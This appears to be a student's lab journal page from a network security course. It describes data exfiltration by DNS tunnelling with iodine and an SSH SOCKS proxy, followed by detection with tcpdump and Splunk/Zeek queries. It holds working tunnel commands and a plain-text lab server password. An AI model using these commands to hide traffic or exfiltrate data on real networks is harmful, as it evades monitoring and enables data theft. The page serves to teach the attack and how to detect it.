[Back: AppLocker](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-350---Lab-12:-Applocker)

[Back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC350-F19)

***

[Lab Guide](https://docs.google.com/document/d/1Ao6jWD0Xo4Lji39jhPJOh1sXzHCgJzjvXuWzoIa8qNU/edit)

**Requirements**
* Rw01 to perform Exfil
* Srv01 to access Splink
* Zeek / Syslog to check for traffic logs
* [IP Assignments](https://docs.google.com/spreadsheets/d/1ve12QBfL7T3xFODqhDR-lGP7tkAqnB78R0EZC1cYupk/edit#gid=0)
* [Iodine Server Creds](https://docs.google.com/spreadsheets/d/15ObYpCZ28lzAxt8HDb-LAF1PWf6XLDGrOuDkwvkt8VE/edit#gid=0)

                                **   

**Goals**
* Perform Data Exfiltration using Iodine. In other words, we will be hiding our normal Internet browsing traffic within DNS traffic
* Use Splunk / Zeek (Bro) to detect exfiltration on network

                            **

**RW01**
* Move to LAN
* IP 172.16.150.55/24
* adjust dns, gateway

**Zeek**
* adjust zeek to monitor LAN instead of DMZ
* new ip 172.16.150.60 /24
* redeploy

                             **

**Installing Iodine and creating a DNS Tunnel**
* on Rw01, install iodine
* * sudo apt install iodine
* connect to iodine server:
* * sudo iodine -I 50 -f -P z00m12345 -r <IPADDR/DOMAIN> sec350.4orensics.com

                           **

**Creating our SOCKS over DNS Server
* On another terminal on rw01:
* * ssh yourname@10.0.0.1 -CND 8888 -g -q
* * [ssh credentials](https://docs.google.com/spreadsheets/d/15ObYpCZ28lzAxt8HDb-LAF1PWf6XLDGrOuDkwvkt8VE/edit?usp=sharing)

                          **

**Configuring Firefox with SOCKS**
* Open Firefox browser; under network settings:
* * use manual proxy settings:
* * * SOCKS Host localhost, port 8888 (SOCKS v5)
* * * no proxy for localhost, 127.0.0.1
* curl -x socks5h://localhost:8888 http://httpbin.org/ip

Check SSH tunnel between Rw01 and iodine server
* sudo tcpdump -i dns0 -n
Check traffic flowing through main ethernet on rw01:
* sudo tcpdump -i ens160 -n

In Splunk:
* index=”zeek” sourcetype=”corelight_dns” id.resp_p=53 | stats count by id.resp_h
* index=”zeek” id.resp_p=53 | stats count by id.orig_h id.resp_h
* eventtype=”corelight_dns” query=* | top limit=20 qtype_name

***

[Back: AppLocker](https://github.com/sambeaudet/Tech-Journal/wiki/SEC-350---Lab-12:-Applocker)

[Back](https://github.com/sambeaudet/Tech-Journal/wiki/SEC350-F19)